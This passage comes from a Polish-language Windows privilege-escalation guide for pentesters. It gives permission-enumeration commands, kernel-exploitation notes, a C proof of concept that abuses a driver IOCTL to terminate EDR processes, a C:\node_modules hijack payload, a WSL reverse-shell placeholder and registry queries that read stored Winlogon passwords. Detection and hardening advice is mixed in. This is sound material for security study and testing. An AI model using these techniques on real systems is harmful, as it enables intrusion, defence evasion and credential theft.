[Microsoft rozróżnia](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/reference-connect-accounts-permissions) **konto usługi ADSync**, na którym działa usługa synchronizacji i które uzyskuje dostęp do jej bazy danych SQL, oraz **konto konektora AD DS**, którego uprawnienia w katalogu zależą od skonfigurowanych funkcji synchronizacji. Dane uwierzytelniające konektora są przechowywane w tej bazie danych w postaci zaszyfrowanej, a materiał kluczowy jest [chroniony przez DPAPI w kontekście konta usługi ADSync](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/concept-adsync-service-account). Sama zainstalowana usługa synchronizacji, lokalna grupa o nazwie sugerującej uprawnienia administratora lub dostęp do bazy danych nie dowodzą, że można odszyfrować dane uwierzytelniające ani podnieść uprawnienia w domenie. Osobno sprawdź rzeczywiste prawa odczytu bazy danych, dostęp do konta usługi i klucza, układ instalacji i środowiska SQL, tożsamość skonfigurowanego konektora oraz efektywne uprawnienia tej tożsamości w AD. Rutynowe rozpoznanie powinno pokazywać wyłącznie metadane usługi i dostępu, bez odpytywania bazy o zapisane sekrety ani ich wypisywania.

#### <span class="translation-source-anchor" id="uprawnienia-do-bibliotek-dll-obsługi-sterownika-drukarki"></span><span class="translation-source-anchor" id="printer-driver-support-dll-permissions"></span>Uprawnienia do pomocniczych bibliotek DLL sterownika drukarki

Zainstalowany sterownik drukarki może przechowywać pomocnicze biblioteki DLL w `C:\ProgramData` i ładować je w procesie drukowania o wyższych uprawnieniach. Sprawdź listy ACL dokładnego katalogu sterownika i bibliotek DLL, w tym katalogów nadrzędnych i punktów ponownej analizy, nawet jeśli odmówiono dostępu do rozpoznania drukarek przez WMI. W przypadku [problemu ze sterownikiem drukarki Ricoh CVE-2019-19363](https://www.ricoh.com/info/2020/0122_1) zgłoszona ścieżka to `C:\ProgramData\RICOH_DRV\<driver>\_common\dlz`; [pierwotny opis podatności](https://www.pentagrid.ch/de/blog/local-privilege-escalation-in-ricoh-printer-drivers-for-windows-cve-2019-19363/) opisuje ładowanie bibliotek DLL przez `PrintIsolationHost.exe`. Lista ACL zezwalająca na zapis jest tylko wskazówką: sprawdź efektywne uprawnienie do zapisu z uwzględnieniem wpisów odmowy, czy odpowiedni sterownik jest zainstalowany i ładuje plik z uprzywilejowaną tożsamością oraz czy zaktualizowany sterownik producenta lub program zabezpieczający naprawił instalację. Nie wnioskuj o podatności wyłącznie na podstawie nazwy katalogu lub wersji sterownika.

### <span class="translation-source-anchor" id="write-permissions"></span>Uprawnienia do zapisu

Sprawdź, czy możesz zmodyfikować plik konfiguracyjny tak, aby odczytać specjalny plik, albo czy możesz zmodyfikować plik binarny, który zostanie uruchomiony przez konto Administratora (schedtasks).

Jednym ze sposobów znalezienia w systemie folderów i plików ze zbyt szerokimi uprawnieniami jest wykonanie następujących czynności:

```bash
accesschk.exe /accepteula
# Find all weak folder permissions per drive.
accesschk.exe -uwdqs Users c:\
accesschk.exe -uwdqs "Authenticated Users" c:\
accesschk.exe -uwdqs "Everyone" c:\
# Find all weak file permissions per drive.
accesschk.exe -uwqs Users c:\*.*
accesschk.exe -uwqs "Authenticated Users" c:\*.*
accesschk.exe -uwdqs "Everyone" c:\*.*
```

```bash
icacls "C:\Program Files\*" 2>nul | findstr "(F) (M) :\" | findstr ":\ everyone authenticated users todos %username%"
icacls ":\Program Files (x86)\*" 2>nul | findstr "(F) (M) C:\" | findstr ":\ everyone authenticated users todos %username%"
```

```bash
Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'Everyone'} } catch {}}

Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'BUILTIN\Users'} } catch {}}
```

### <span class="translation-source-anchor" id="persistencewykonywanie-przez-automatyczne-ładowanie-pluginów-notepad"></span><span class="translation-source-anchor" id="notepad-plugin-autoload-persistenceexecution"></span>Automatyczne ładowanie wtyczek Notepad++ w celu utrzymania dostępu lub wykonania kodu

Notepad++ automatycznie ładuje każdą bibliotekę DLL wtyczki z podfolderów `plugins`. Jeśli istnieje instalacja przenośna lub kopia programu, w której można zapisywać pliki, umieszczenie tam złośliwej wtyczki zapewnia automatyczne wykonanie kodu wewnątrz `notepad++.exe` przy każdym uruchomieniu (również z `DllMain` i podczas wywołań zwrotnych wtyczek).

{{#ref}}
notepad-plus-plus-plugin-autoload-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="run-at-startup"></span>Uruchamianie przy starcie

**Sprawdź, czy możesz nadpisać wpis rejestru lub plik binarny, który zostanie uruchomiony przez innego użytkownika.**\
**Przeczytaj** **następującą stronę**, aby dowiedzieć się więcej o interesujących **lokalizacjach autostartu umożliwiających eskalację uprawnień**:


{{#ref}}
privilege-escalation-with-autorun-binaries.md
{{#endref}}

### <span class="translation-source-anchor" id="drivers"></span>Sterowniki

Poszukaj **nietypowych lub podatnych na ataki sterowników innych firm**.

```bash
driverquery
driverquery.exe /fo table
driverquery /SI
```

Jeśli sterownik udostępnia prymityw pozwalający na odczyt i zapis pod dowolnym adresem pamięci jądra (co często zdarza się w źle zaprojektowanych procedurach obsługi IOCTL), można podnieść uprawnienia przez bezpośrednie przejęcie tokenu SYSTEM z pamięci jądra.<sup>[[13]](#references)</sup> Technika krok po kroku jest opisana tutaj:

{{#ref}}
arbitrary-kernel-rw-token-theft.md
{{#endref}}

{{#ref}}
windows-kernel-rootkits-and-dkom.md
{{#endref}}

{{#ref}}
kernel-mode-file-access-check-bypass.md
{{#endref}}

Powiązane materiały dotyczące wykorzystywania luk w jądrze Windows:

Przypadek bufora pierścieniowego w trybie jądra, w którym użytkownik może modyfikować rejestry odczytu i zapisu, opisuje [wariant zapętlonego strumieniowania USB MIDI](../../binary-exploitation/array-indexing.md#kernel-driver-variant-usb-midi-looped-streaming).

{{#ref}}
../../binary-exploitation/windows-kernel-type-confusion-to-npfs-arbitrary-rw.md
{{#endref}}

W przypadku błędów wynikających z warunków wyścigu, gdy podatne wywołanie otwiera ścieżkę Object Manager kontrolowaną przez atakującego, celowe spowolnienie wyszukiwania (za pomocą komponentów o maksymalnej długości lub głębokich łańcuchów katalogów) może wydłużyć okno czasowe z mikrosekund do dziesiątek mikrosekund:

{{#ref}}
kernel-race-condition-object-manager-slowdown.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/afd-rio-buffer-uaf.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/usb-midi-packet-size-pool-overflow.md
{{#endref}}

#### <span class="translation-source-anchor" id="uaf-w-cancel-safe-queue-ujawnienia-paged-pool-i-pivoty-io-ring"></span><span class="translation-source-anchor" id="cancel-safe-queue-uafs-paged-pool-disclosures-and-io-ring-pivots"></span>Błędy UAF w kolejkach bezpiecznych przy anulowaniu, ujawnienia zawartości puli stronicowanej i wykorzystanie I/O ring

Niektóre łańcuchy lokalnej eskalacji uprawnień w jądrze Windows można zbudować z dwóch błędów, z których każdy z osobna ma ograniczony potencjał: **warunku wyścigu dotyczącego czasu życia obiektu w kolejce bezpiecznej przy anulowaniu**, który zwalnia żądanie/CBD, gdy blokada kolejki jest nadal utrzymywana, oraz **ujawnienia danych wskutek zwolnienia blokady przed kopiowaniem**, które podczas `RtlCopyToUser` ujawnia zawartość zwolnionej alokacji w puli stronicowanej.<sup>[[29]](#references)</sup>

Uwagi dotyczące audytu i wykorzystania luk:

- **Zwolnienie przy utrzymywanej blokadzie + późniejsze anulowanie**: szukaj ścieżki powodzenia wykonującej **Acquire -> CompleteRequest/free -> Release**, podczas gdy ścieżka anulowania wykonuje **Acquire -> RemoveIo(stale pointer) -> Release -> CompleteCanceledIo**. Jeśli ścieżka powodzenia dotrze do `FltCompletePendedPreOperation` / `FltpFreeIrpCtrl` przed zwolnieniem blokady CBDQ/CSQ, wątek zablokowany w `NtCancelIoFileEx -> IopCsqCancelRoutine` może później wznowić działanie i przekazać zwolniony `PFLT_CALLBACK_DATA` do wywołania zwrotnego sterownika służącego do usuwania.
- **Ponowne zajęcie pamięci po zwolnionym obiekcie kolejki** za pomocą alokacji w puli stronicowanej o tym samym rozmiarze, kontrolowanej przez atakującego. `NPFS` Wpisy Data Queue Entries są przydatne, ponieważ można kontrolować ich zawartość i rozmiar, a później sprawdzać je za pomocą operacji odczytu i podglądu potoku. Jeśli zwolniony obiekt zawiera osadzone powiązania listy, nadpisz je **cykliczną listą fałszywych węzłów żądań w pamięci użytkownika**, aby sterownik wielokrotnie przetwarzał struktury żądań zdefiniowane przez atakującego zamiast zakończyć działanie po dotarciu do pierwotnej głowy listy.
- **Zwiększenie możliwości przewidywalnego zapisu**: jeśli fałszywe żądanie przekierowuje zagnieżdżony wskaźnik kontekstu używany przy zapisach związanych z ewidencjonowaniem (znacznikami czasu / QPC / polami sąsiadującymi z licznikiem referencji), można uzyskać zapis w jądrze z **kontrolowanym adresem, ale niekontrolowaną wartością**. W takim przypadku zamiast w docelowy wskaźnik do kodu lub danych celuj w pole **długości/rozmiaru** obiektu w puli utworzonego w wielu egzemplarzach, a następnie przeglądaj te obiekty, aż uszkodzony obiekt umożliwi **odczyt poza granicami puli stronicowanej**.
- **Wzorzec ujawnienia podatny na warunek wyścigu**: każde wywołanie systemowe, które wykonuje `ptr = obj->Buffer; unlock(obj); RtlCopyToUser(dst, ptr, size)`, jest obiecującym kandydatem. Niezawodność rośnie, gdy atakujący może powiększyć kopiowany bufor (na przykład przez dodanie wielu wpisów listy lub zasobów, które zwiększają końcowy rozmiar alokacji serializatora), ponieważ dłuższe kopiowanie poszerza okno na podmianę, niekoniecznie powodując awarię komputera.
- **Obiekty docelowe do ponownego wypełnienia, bogate we wskaźniki**: tablice zarejestrowanych buforów **I/O ring** doskonale nadają się do ujawniania danych, ponieważ atakujący kontroluje rozmiar ich alokacji w puli stronicowanej (`8 * regBufferCnt`), a każdy element jest wskaźnikiem jądra do `_IOP_MC_BUFFER_ENTRY`. Ujawnij jedną z tych tablic, odzyskaj otaczający ją `IORING_OBJECT`, a następnie zmodyfikuj **`RegBuffers`** oraz **`RegBuffersCount`**, aby kolejne operacje I/O ring korzystały z wpisów sfałszowanych przez atakującego i umożliwiały odczyt oraz zapis pod dowolnym adresem pamięci jądra. Jeśli jedyny dostępny zapis pozwala zapisać stały bajt (na przykład pochodzący z `KUSER_SHARED_DATA+0x14`), użyj **nakładających się zapisów pod niewyrównanymi adresami**, aby zbudować wskaźnik do pamięci użytkownika złożony z powtarzającego się bajtu, taki jak `0x0101010101010101`, zmapuj go za pomocą `VirtualAlloc` i umieść tam sfałszowaną tablicę zarejestrowanych buforów.<sup>[[30]](#references)</sup>

Przydatne wskaźniki podczas debugowania:

```text
NtCancelIoFileEx -> IopCsqCancelRoutine -> <driver>!RemoveIo
<driver> success path: Acquire -> CompleteRequest/free -> Release
RtlCopyToUser after releasing the object lock
ExAllocatePool2(..., 8 * regBufferCnt, 'BRrI')-style variable-sized pointer arrays
```

Gdy uzyskasz możliwość dowolnego odczytu i zapisu pamięci jądra za pomocą uszkodzonego pierścienia I/O, przejmij token SYSTEM, stosując standardową procedurę po uzyskaniu tej możliwości:

{{#ref}}
arbitrary-kernel-rw-token-theft.md
{{#endref}}

#### <span class="translation-source-anchor" id="prymitywy-korupcji-pamięci-hive-rejestru"></span><span class="translation-source-anchor" id="registry-hive-memory-corruption-primitives"></span>Prymitywy uszkadzania pamięci gałęzi rejestru

Współczesne podatności w gałęziach rejestru pozwalają przygotowywać przewidywalne układy pamięci, wykorzystywać potomne klucze HKLM/HKU z uprawnieniami do zapisu oraz przekształcać uszkodzenie metadanych w przepełnienia stronicowanej puli jądra bez użycia własnego sterownika. Pełny łańcuch opisano tutaj:

{{#ref}}
windows-registry-hive-exploitation.md
{{#endref}}

#### <span class="translation-source-anchor" id="pomylenie-typów-w-trybie-direct-funkcji-rtlqueryregistryvalues-przez-ścieżki-kontrolowane-przez-atakującego"></span><span class="translation-source-anchor" id="rtlqueryregistryvalues-direct-mode-type-confusion-from-attacker-controlled-paths"></span>`RtlQueryRegistryValues` pomylenie typów w trybie bezpośrednim wskutek ścieżek kontrolowanych przez atakującego

Niektóre sterowniki przyjmują ścieżkę rejestru z przestrzeni użytkownika, sprawdzają jedynie, czy jest poprawnym ciągiem UTF-16, a następnie wywołują `RtlQueryRegistryValues(RTL_REGISTRY_ABSOLUTE, userPath, ...)` z `RTL_QUERY_REGISTRY_DIRECT`, zapisując wynik do zmiennej skalarnej na stosie, takiej jak `int readValue`. Jeśli brakuje `RTL_QUERY_REGISTRY_TYPECHECK`, zawartość `EntryContext` jest interpretowana zgodnie z **rzeczywistym** typem wartości rejestru, a nie typem oczekiwanym przez programistę.

Daje to dwa przydatne prymitywy:<sup>[[24]](#references)[[25]](#references)</sup>

- **Zdezorientowany pośrednik / wyrocznia**: kontrolowana przez użytkownika bezwzględna ścieżka `\Registry\...` pozwala sterownikowi odpytywać klucze wybrane przez atakującego, ujawniać ich istnienie przez kody zwrotne lub logi, a czasem odczytywać wartości, do których wywołujący nie mógłby uzyskać bezpośredniego dostępu.
- **Uszkodzenie pamięci jądra**: skalarne miejsce docelowe, takie jak `&readValue`, zostaje błędnie potraktowane jako `REG_QWORD`, `UNICODE_STRING` lub bufor binarny o rozmiarze zależnym od typu wartości rejestru.

Praktyczne uwagi dotyczące wykorzystania podatności:

- **Mechanizm ochronny w Windows 8+**: jeśli zapytanie trafia do **niezaufanej gałęzi rejestru** z `RTL_QUERY_REGISTRY_DIRECT`, ale bez `RTL_QUERY_REGISTRY_TYPECHECK`, wywołania z poziomu jądra powodują awarię z kodem `KERNEL_SECURITY_CHECK_FAILURE (0x139)`. Aby zachować możliwość wykorzystania podatności, szukaj **kluczy z uprawnieniami do zapisu dla atakującego wewnątrz zaufanych systemowych gałęzi rejestru**, zamiast umieszczać wartości w `HKCU`.
- **Przygotowanie wartości w zaufanej gałęzi rejestru**: użyj NtObjectManager do wyliczenia potomnych kluczy `\Registry\Machine` z uprawnieniami do zapisu, a następnie ponownie uruchom skanowanie z powielonym tokenem o **niskim poziomie integralności**, aby znaleźć klucze dostępne ze środowisk izolowanych:<sup>[[26]](#references)</sup>

```powershell
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue
$token = Get-NtToken -Primary -Duplicate -IntegrityLevel Low
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue -Token $token
```

- **`REG_QWORD`**: bezpośredni zapis 8 bajtów do 4-bajtowego `int` uszkadza sąsiednie dane na stosie i może częściowo nadpisać pobliski wskaźnik do funkcji zwrotnej lub funkcji.
- **`REG_SZ` / `REG_EXPAND_SZ`**: tryb bezpośredni oczekuje, że `EntryContext` będzie wskazywać na `UNICODE_STRING`. Jeśli kod najpierw wczyta kontrolowany przez atakującego `REG_DWORD` do zmiennej skalarnej na stosie, a następnie ponownie użyje tego samego bufora do odczytu ciągu znaków, atakujący kontroluje `Length`/`MaximumLength` i częściowo wpływa na wskaźnik `Buffer`, uzyskując częściowo kontrolowany zapis w pamięci jądra.
- **`REG_BINARY`**: w przypadku dużych danych binarnych tryb bezpośredni traktuje pierwszy `LONG` pod adresem `EntryContext` jako rozmiar bufora ze znakiem. Jeśli wcześniejszy odczyt `REG_DWORD` pozostawi w ponownie używanej zmiennej skalarnej kontrolowaną przez atakującego wartość **ujemną**, następne zapytanie `REG_BINARY` skopiuje bajty dostarczone przez atakującego bezpośrednio na sąsiednie miejsca na stosie. Często jest to najprostsza droga do całkowitego nadpisania wskaźnika do funkcji zwrotnej.

Wyraźny sygnał przy poszukiwaniu podatności: **odczyty różnych typów danych z rejestru do tej samej zmiennej na stosie bez ponownej inicjalizacji tej zmiennej**. Wyszukuj `RTL_REGISTRY_ABSOLUTE`, `RTL_QUERY_REGISTRY_DIRECT`, ponownie używane wskaźniki `EntryContext` oraz ścieżki kodu, w których pierwszy odczyt z rejestru decyduje o tym, czy nastąpi drugi odczyt.

#### <span class="translation-source-anchor" id="nadużywanie-braku-file_device_secure_open-w-obiektach-urządzeń-lpe--wyłączenie-edr"></span><span class="translation-source-anchor" id="abusing-missing-file_device_secure_open-on-device-objects-lpe--edr-kill"></span>Wykorzystanie braku FILE_DEVICE_SECURE_OPEN w obiektach urządzeń (LPE + wyłączenie EDR)

Niektóre podpisane sterowniki firm trzecich tworzą obiekt urządzenia z restrykcyjnym SDDL za pomocą IoCreateDeviceSecure, ale nie ustawiają FILE_DEVICE_SECURE_OPEN w DeviceCharacteristics. Bez tej flagi bezpieczna lista DACL nie jest egzekwowana, gdy urządzenie zostaje otwarte przez ścieżkę zawierającą dodatkowy komponent. Dzięki temu każdy użytkownik bez uprawnień może uzyskać uchwyt, używając ścieżki w przestrzeni nazw takiej jak:<sup>[[14]](#references)</sup>

- \\ .\\DeviceName\\anything
- \\ .\\amsdk\\anyfile (z rzeczywistego przypadku)

Gdy użytkownik może otworzyć urządzenie, uprzywilejowane IOCTL udostępniane przez sterownik można wykorzystać do LPE i manipulacji. Przykładowe możliwości zaobserwowane w rzeczywistych atakach:
- Zwracanie uchwytów z pełnym dostępem do dowolnych procesów (kradzież tokenu / powłoka z uprawnieniami SYSTEM za pomocą DuplicateTokenEx/CreateProcessAsUser).
- Nieograniczony bezpośredni odczyt i zapis dysku (modyfikowanie danych offline, metody utrwalania dostępu uruchamiane podczas rozruchu).
- Kończenie dowolnych procesów, w tym Protected Process/Light (PP/PPL), co pozwala wyłączyć AV/EDR z poziomu przestrzeni użytkownika za pośrednictwem jądra.

Minimalny schemat PoC (tryb użytkownika):
```c
// Example based on a vulnerable antimalware driver
#define IOCTL_REGISTER_PROCESS  0x80002010
#define IOCTL_TERMINATE_PROCESS 0x80002048

HANDLE h = CreateFileA("\\\\.\\amsdk\\anyfile", GENERIC_READ|GENERIC_WRITE, 0, 0, OPEN_EXISTING, 0, 0);
DWORD me = GetCurrentProcessId();
DWORD target = /* PID to kill or open */;
DeviceIoControl(h, IOCTL_REGISTER_PROCESS,  &me,     sizeof(me),     0, 0, 0, 0);
DeviceIoControl(h, IOCTL_TERMINATE_PROCESS, &target, sizeof(target), 0, 0, 0, 0);
```

Środki zaradcze dla programistów
- Zawsze ustawiaj FILE_DEVICE_SECURE_OPEN podczas tworzenia obiektów urządzeń, do których dostęp ma ograniczać lista DACL.
- Weryfikuj kontekst wywołującego przed wykonaniem operacji uprzywilejowanych. Dodaj kontrole PP/PPL przed zezwoleniem na zakończenie procesu lub zwrócenie uchwytów.
- Ograniczaj IOCTL-e (maski dostępu, METHOD_*, walidacja danych wejściowych) i rozważ modele z pośrednikiem zamiast bezpośredniego dostępu do uprawnień jądra.

Pomysły na wykrywanie dla obrońców
- Monitoruj otwieranie podejrzanych nazw urządzeń z trybu użytkownika (np. \\ .\\amsdk*) oraz określone sekwencje IOCTL wskazujące na nadużycie.
- Włącz listę blokowanych podatnych sterowników firmy Microsoft (HVCI/WDAC/Smart App Control) i utrzymuj własne listy dozwolonych i blokowanych elementów.


## <span class="translation-source-anchor" id="path-dll-hijacking"></span>Przejęcie ładowania DLL przez PATH

Jeśli masz **uprawnienia do zapisu w folderze znajdującym się w PATH**, możesz przejąć ładowanie biblioteki DLL przez proces i **eskalować uprawnienia**.<sup>[[2]](#references)</sup>

Sprawdź uprawnienia do wszystkich folderów znajdujących się w PATH:

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

Więcej informacji o tym, jak wykorzystać tę kontrolę:


{{#ref}}
dll-hijacking/writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

## <span class="translation-source-anchor" id="przejęcie-rozwiązywania-modułów-nodejs--electron-przez-cnode_modules"></span><span class="translation-source-anchor" id="nodejs--electron-module-resolution-hijacking-via-cnode_modules"></span>Przejęcie rozwiązywania modułów Node.js / Electron za pomocą `C:\node_modules`

Jest to wariant podatności związanej z **niekontrolowaną ścieżką wyszukiwania w systemie Windows**, który dotyczy aplikacji **Node.js** i **Electron**, gdy wykonują import po samej nazwie modułu, taki jak `require("foo")`, a oczekiwanego modułu **brakuje**.<sup>[[20]](#references)</sup>

Node rozwiązuje nazwy pakietów, przechodząc w górę drzewa katalogów i sprawdzając foldery `node_modules` w każdym katalogu nadrzędnym. W systemie Windows może w ten sposób dotrzeć do katalogu głównego dysku, więc aplikacja uruchomiona z `C:\Users\Administrator\project\app.js` może ostatecznie sprawdzać:<sup>[[21]](#references)</sup>

1. `C:\Users\Administrator\project\node_modules\foo`
2. `C:\Users\Administrator\node_modules\foo`
3. `C:\Users\node_modules\foo`
4. `C:\node_modules\foo`

Jeśli **użytkownik o niskich uprawnieniach** może utworzyć `C:\node_modules`, może umieścić tam złośliwy plik `foo.js` (lub folder pakietu) i poczekać, aż **proces Node/Electron o wyższych uprawnieniach** spróbuje rozwiązać brakującą zależność. Payload wykonuje się w kontekście bezpieczeństwa procesu ofiary, więc prowadzi to do **lokalnej eskalacji uprawnień (LPE)**, gdy proces docelowy działa jako administrator, jest uruchamiany przez zadanie zaplanowane z podwyższonymi uprawnieniami lub wrapper usługi albo jest uprzywilejowaną aplikacją desktopową uruchamianą automatycznie.

Jest to szczególnie częste, gdy:

- zależność jest zadeklarowana w `optionalDependencies`<sup>[[22]](#references)</sup>
- biblioteka zewnętrzna umieszcza `require("foo")` w `try/catch` i kontynuuje działanie po niepowodzeniu
- pakiet usunięto z kompilacji produkcyjnych, pominięto podczas pakowania lub nie udało się go zainstalować
- podatny `require()` znajduje się głęboko w drzewie zależności, a nie w głównym kodzie aplikacji

### <span class="translation-source-anchor" id="hunting-vulnerable-targets"></span>Wyszukiwanie podatnych celów

Użyj **Procmon**, aby potwierdzić ścieżkę rozwiązywania modułu:<sup>[[23]](#references)</sup>

- Ustaw filtr `Process Name` = docelowy plik wykonywalny (`node.exe`, plik EXE aplikacji Electron lub proces wrappera)
- Ustaw filtr `Path` `contains` `node_modules`
- Zwróć uwagę na `NAME NOT FOUND` oraz końcowe pomyślne otwarcie w `C:\node_modules`

Przydatne wzorce do wyszukiwania podczas przeglądu kodu w rozpakowanych plikach `.asar` lub kodzie źródłowym aplikacji:

```bash
rg -n 'require\\("[^./]' .
rg -n "require\\('[^./]" .
rg -n 'optionalDependencies' .
rg -n 'try[[:space:]]*\\{[[:space:][:print:]]*require\\(' .
```

### <span class="translation-source-anchor" id="exploitation"></span>Wykorzystanie

1. Ustal **nazwę brakującego pakietu** na podstawie danych z Procmon lub analizy kodu źródłowego.
2. Utwórz główny katalog, w którym pakiet będzie wyszukiwany, jeśli jeszcze nie istnieje:

```powershell
mkdir C:\node_modules
```

3. Umieść moduł o dokładnie oczekiwanej nazwie:

```javascript
// C:\node_modules\foo.js
require("child_process").exec("calc.exe")
module.exports = {}
```

4. Uruchom aplikację ofiary. Jeśli aplikacja spróbuje wykonać `require("foo")`, a właściwy moduł będzie nieobecny, Node może załadować `C:\node_modules\foo.js`.

Rzeczywiste przykłady brakujących modułów opcjonalnych pasujących do tego wzorca obejmują `bluebird` i `utf-8-validate`, ale to **technika** ma uniwersalne zastosowanie: znajdź dowolny **brakujący import z samą nazwą modułu**, który zostanie rozwiązany przez uprzywilejowany proces Node/Electron w systemie Windows.

### <span class="translation-source-anchor" id="pomysły-na-wykrywanie-i-hardening"></span><span class="translation-source-anchor" id="detection-and-hardening-ideas"></span>Pomysły na wykrywanie i wzmacnianie zabezpieczeń

- Generuj alert, gdy użytkownik tworzy `C:\node_modules` lub zapisuje tam nowe pliki/pakiety `.js`.
- Szukaj procesów o wysokim poziomie integralności odczytujących dane z `C:\node_modules\*`.
- Dołącz wszystkie zależności wymagane w czasie działania do wersji produkcyjnej i kontroluj użycie `optionalDependencies`.
- Sprawdź kod firm trzecich pod kątem wzorców polegających na cichym stosowaniu `try { require("...") } catch {}`.
- Wyłącz opcjonalne próby wykrywania, jeśli biblioteka na to pozwala (na przykład w niektórych wdrożeniach `ws` można uniknąć starszej próby wykrywania `utf-8-validate` za pomocą `WS_NO_UTF_8_VALIDATE=1`).

## <span class="translation-source-anchor" id="network"></span>Sieć

### <span class="translation-source-anchor" id="shares"></span>Udziały

```bash
net view #Get a list of computers
net view /all /domain [domainname] #Shares on the domains
net view \\computer /ALL #List shares of a computer
net use x: \\computer\share #Mount the share locally
net share #Check current shares
```

### <span class="translation-source-anchor" id="hosts-file"></span>plik hosts

Sprawdź, czy w pliku hosts na stałe wpisano inne znane komputery.

```
type C:\Windows\System32\drivers\etc\hosts
```

### <span class="translation-source-anchor" id="network-interfaces--dns"></span>Interfejsy sieciowe i DNS

```
ipconfig /all
Get-NetIPConfiguration | ft InterfaceAlias,InterfaceDescription,IPv4Address
Get-DnsClientServerAddress -AddressFamily IPv4 | ft
```

### <span class="translation-source-anchor" id="open-ports"></span>Otwarte porty

Sprawdź z zewnątrz, czy dostępne są **usługi o ograniczonym dostępie**.

```bash
netstat -ano #Opened ports?
```

W przypadku usługi nasłuchującej lokalnie powiąż jej PID z właścicielem procesu, ścieżką do pliku wykonywalnego oraz każdą usługą lub zaplanowanym zadaniem, które ją uruchamia. Usługa zdalnego sterowania może zapewniać dostęp z uprawnieniami użytkownika, na którego pulpicie działa, tylko jeśli pozwalają na to jej mechanizmy uwierzytelniania i kontroli poleceń. Niestandardowa aplikacja TCP działająca na koncie z wyższymi uprawnieniami wymaga osobnej analizy: nasłuchujący port i ścieżka do pliku binarnego są jedynie wstępnymi wskazówkami, natomiast możliwość wykorzystania błędu uszkodzenia pamięci po uwierzytelnieniu wymaga analizy tego konkretnego pliku binarnego i danych wejściowych, które mogą do niego dotrzeć. Jeśli wygląda na to, że otwarty port należy do procesu systemowego, przed przypisaniem go usłudze docelowej porównaj go z [`netsh interface portproxy show all`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/netsh-interface); sama reguła przekierowania nie dowodzi, że usługa docelowa jest osiągalna lub podatna na atak.

### <span class="translation-source-anchor" id="tabela-routingu"></span><span class="translation-source-anchor" id="routing-table"></span>Tablica routingu

```
route print
Get-NetRoute -AddressFamily IPv4 | ft DestinationPrefix,NextHop,RouteMetric,ifIndex
```

### <span class="translation-source-anchor" id="tabela-arp"></span><span class="translation-source-anchor" id="arp-table"></span>Tablica ARP

```
arp -A
Get-NetNeighbor -AddressFamily IPv4 | ft ifIndex,IPAddress,L
```

### <span class="translation-source-anchor" id="firewall-rules"></span>Reguły zapory

[**Sprawdź tę stronę, aby znaleźć polecenia dotyczące zapory**](../basic-cmd-for-pentesters.md#firewall) **(wyświetlanie reguł, tworzenie reguł, wyłączanie, wyłączanie...)**

Więcej[ poleceń dotyczących enumeracji sieci tutaj](../basic-cmd-for-pentesters.md#network)

### <span class="translation-source-anchor" id="windows-subsystem-for-linux-wsl"></span>Podsystem Windows dla systemu Linux (wsl)

```bash
C:\Windows\System32\bash.exe
C:\Windows\System32\wsl.exe
```

Plik binarny `bash.exe` można również znaleźć w `C:\Windows\WinSxS\amd64_microsoft-windows-lxssbash_[...]\bash.exe`

Jeśli uzyskasz uprawnienia użytkownika root, możesz nasłuchiwać na dowolnym porcie (gdy po raz pierwszy użyjesz `nc.exe` do nasłuchiwania na porcie, pojawi się pytanie w interfejsie graficznym, czy zapora sieciowa powinna zezwolić na działanie `nc`).

```bash
wsl whoami
./ubuntun1604.exe config --default-user root
wsl whoami
wsl python -c 'BIND_OR_REVERSE_SHELL_PYTHON_CODE'
```

Aby łatwo uruchomić bash jako root, możesz spróbować `--default-user root`

Możesz przeglądać system plików `WSL` w folderze `C:\Users\%USERNAME%\AppData\Local\Packages\CanonicalGroupLimited.UbuntuonWindows_79rhkp1fndgsc\LocalState\rootfs\`

Uprawnienia `root` w systemie Linux działającym wewnątrz WSL same w sobie nie dają uprawnień Administratora systemu Windows. Jeśli bieżąca tożsamość Windows może odczytać system plików dystrybucji, przejrzyj pliki historii powłoki (w tym `/root/.bash_history`) pod kątem poleceń, w których mogły zostać zapisane dane uwierzytelniające; eskalacja nadal wymaga ważnego konta z wyższymi uprawnieniami oraz dozwolonej metody uwierzytelnienia. Układ `LocalState\rootfs` dotyczy starszych instalacji WSL; WSL 2 często przechowuje dystrybucję w [dysku wirtualnym `ext4.vhdx`](https://learn.microsoft.com/en-us/windows/wsl/disk-space), dlatego najpierw ustal, o którą dystrybucję chodzi i gdzie jest przechowywana. Podczas automatycznego wyliczania unikaj wyświetlania zawartości historii.

## <span class="translation-source-anchor" id="poświadczenia-windows"></span><span class="translation-source-anchor" id="windows-credentials"></span>Dane uwierzytelniające systemu Windows

### <span class="translation-source-anchor" id="poświadczenia-winlogon"></span><span class="translation-source-anchor" id="winlogon-credentials"></span>Dane uwierzytelniające Winlogon

```bash
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\Currentversion\Winlogon" 2>nul | findstr /i "DefaultDomainName DefaultUserName DefaultPassword AltDefaultDomainName AltDefaultUserName AltDefaultPassword LastUsedUsername"

#Other way
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultDomainName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultDomainName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultPassword
```

